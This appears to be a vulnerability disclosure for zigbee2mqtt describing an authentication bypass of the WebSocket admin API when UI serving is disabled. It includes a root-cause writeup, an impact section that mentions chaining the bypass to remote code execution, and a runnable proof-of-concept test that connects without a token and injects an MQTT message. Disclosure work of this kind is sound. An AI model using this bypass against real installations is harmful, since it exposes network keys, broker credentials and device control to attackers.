# zigbee2mqtt — auth_token validation bypass, unauthenticated admin API access (CAN-2026-2045517)

**MITRE CAN:** CAN-2026-2045517
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror.  
**Contact:** waterhunter2000@gmail.com

---

## Finding writeup

```
# CAN-2026-2045517 — zigbee2mqtt frontend auth_token 在 disable_ui_serving 模式下被静默跳过

> 目标：Koenkk/zigbee2mqtt（IoT Zigbee↔MQTT 桥，15.8k stars）
> 类型：CWE-863 Incorrect Authorization（配置组合导致鉴权整体失效）
> 影响：`frontend.disable_ui_serving: true` + `frontend.auth_token` 组合 → WS API 无鉴权
> 提交：MITRE CNA-LR **CAN-2026-2045517**（2026-11-26 提交成功，Reserved 表已消失）
> 厂商通报：koenkanters94@gmail.com（2026-11-26，Sent 核实）
> 公开证明：https://github.com/waterhunter2000-svg/vulnerability-reports/issues/16（匿名 200）

## 根因
`lib/extension/frontend.ts` 的 auth_token 校验**只存在于 onUpgrade()**：
- 正常分支：`this.server.on("upgrade", this.onUpgrade)` → token 不符 close(4401)
- `disable_ui_serving` 分支（start() 首段）：直接 `new WebSocket.Server({port, host, path})`，**onUpgrade 从未注册**，而 `wss.on("connection", this.onWebSocketConnection)` 照常绑定 → 所有连接无条件放行

## 运行时复现（master，真实 socket，vitest）
`poc_authbypass.test.ts`（本目录）两用例：
1. **control**：正常模式 + auth_token，无 token 连接 → upgrade 后被 4401 关闭 ✓
2. **bypass**：disable_ui_serving + auth_token，无 token 连接 → **连接成功**，注入
   `{topic:"poc_authbypass", payload:{proof:true}}` → `mqtt.onMessage("zigbee2mqtt/poc_authbypass", ...)` 被调用 ✓

## 影响
- 该模式下任意网络可达客户端无鉴权驱动完整 bridge request API：
  backup（泄露 Zigbee network_key + MQTT broker 凭据）、permit_join、删设备、OTA
- 放大器：`advanced.enable_external_js` **默认 true** → 无鉴权可达 CVE-2026-71279 的 sink
  （`bridge/request/extension/save` 路径穿越 + 动态 import = RCE；注意 master 的
  `externalJS.ts getFilePath()` 仍是裸 `path.join`，**该 CVE 的修复尚未落到 master**）

## 查重
- NVD `zigbee2mqtt`：仅 CVE-2026-71279（extension/save 穿越，根因不同——本条是鉴权缺失）
- 仓库 advisories：0；issues 提及 disable_ui_serving+auth：0

## 复测要点
```bash
pnpm install --frozen-lockfile
npx vitest run --config ./test/vitest.config.mts test/extensions/poc_authbypass.test.ts
# 两用例需放在 test/extensions/ 目录下（目录决定 vitest 环境）
```

## 文件
| 文件 | 说明 |
|---|---|
| poc_authbypass.test.ts | control + bypass 两用例（真实 socket） |
```

## PoC test

```typescript
// PoC: disable_ui_serving 跳过 auth_token —— 真实 socket、直接实例化 Frontend
import {afterEach, beforeEach, describe, expect, it, vi} from "vitest";
import * as data from "../mocks/data";
import WebSocket from "ws";
import * as wsNs from "ws";
import fs from "node:fs";
import {mockLogger} from "../mocks/logger";
import Frontend from "../../lib/extension/frontend";
import EventBus from "../../lib/eventBus";
import * as settings from "../../lib/util/settings";

const {mockLogger} = vi.hoisted(() => ({
    mockLogger: {
        log: vi.fn(), init: vi.fn(), info: vi.fn(), warning: vi.fn(),
        error: vi.fn(), debug: vi.fn(), cleanup: vi.fn(), logOutput: vi.fn(),
        add: vi.fn(), addTransport: vi.fn(), removeTransport: vi.fn(),
        setLevel: vi.fn(), getLevel: vi.fn(), setNamespacedLevels: vi.fn(),
        setDefaultsForNamespace: vi.fn(),
    },
}));

vi.mock("../../lib/util/logger", () => ({default: mockLogger}));

vi.mock("ws", async () => {
    const {createRequire} = await import("node:module");
    const req = createRequire(import.meta.url);
    const W: any = req("ws");
    return {default: W, Server: W.Server, WebSocket: W};
});

vi.mock("zigbee2mqtt-windfront", () => ({default: {getPath: (): string => "frontend-path"}}));
vi.mock("../../lib/util/staticFileServer", () => ({createStaticFileServer: vi.fn()}));

const TOKEN = "SUPERSECRET123";
const PORT = 18081;

const stubZigbee = {pro: vi.fn()} as any;
const stubMqtt = {onMessage: vi.fn(), retainedMessages: {}} as any;
const stubState = {} as any;

let fe: Frontend;
let eventBus: EventBus;

describe("PoC: disable_ui_serving auth bypass", () => {
    beforeEach(() => {
        data.writeDefaultConfiguration();
        data.writeDefaultState();
        settings.reRead();
    });
    afterEach(async () => { if (fe) { await fe.stop(); fe = undefined as any; } });

    it("control: 正常模式，无 token -> 4401 拒绝", async () => {
        settings.set(["frontend"], {enabled: true, port: PORT, host: "127.0.0.1", auth_token: TOKEN});
        eventBus = new EventBus();
        fe = new Frontend(stubZigbee, stubMqtt, stubState, vi.fn(), eventBus, vi.fn(), vi.fn(), vi.fn());
        await fe.start();

        const result = await new Promise<{opened: boolean; closeCode: number | undefined}>((resolve) => {
            const ws = new WebSocket(`ws://127.0.0.1:${PORT}/api`);
            ws.on("open", () => { /* upgrade 先成功，随后被 4401 关闭 */ });
            ws.on("close", (code) => resolve({opened: true, closeCode: code}));
            ws.on("error", () => resolve({opened: false, closeCode: undefined}));
        });
        expect(result.opened).toBe(true);      // upgrade 完成
        expect(result.closeCode).toBe(4401);   // 随即被 auth_token 校验关闭
    });

    it("bypass: disable_ui_serving=true -> 无 token 匿名连接成功，且注入任意 MQTT 主题", async () => {
        settings.set(["frontend"], {enabled: true, port: PORT, host: "127.0.0.1", auth_token: TOKEN, disable_ui_serving: true});
        eventBus = new EventBus();
        fe = new Frontend(stubZigbee, stubMqtt, stubState, vi.fn(), eventBus, vi.fn(), vi.fn(), vi.fn());
        await fe.start();

        const ws = new WebSocket(`ws://127.0.0.1:${PORT}/api`);   // 无 token
        await new Promise<void>((res, rej) => { ws.on("open", () => res()); ws.on("error", (e) => rej(e)); });
        await new Promise((r) => setTimeout(r, 500));
        ws.send(JSON.stringify({topic: "poc_authbypass", payload: {proof: true}}));
        await new Promise((r) => setTimeout(r, 1000));
        fs.writeFileSync("/tmp/poc_dbg2.txt", "onMsgCalls="+stubMqtt.onMessage.mock.calls.length
            +" args="+JSON.stringify(stubMqtt.onMessage.mock.calls.slice(0,2))
            +" logErr="+JSON.stringify(mockLogger.error.mock.calls.map(c=>String(c[0]).slice(0,80))));

        expect(stubMqtt.onMessage).toHaveBeenCalledWith("zigbee2mqtt/poc_authbypass", expect.any(Buffer));
        ws.close();
    });
});
```
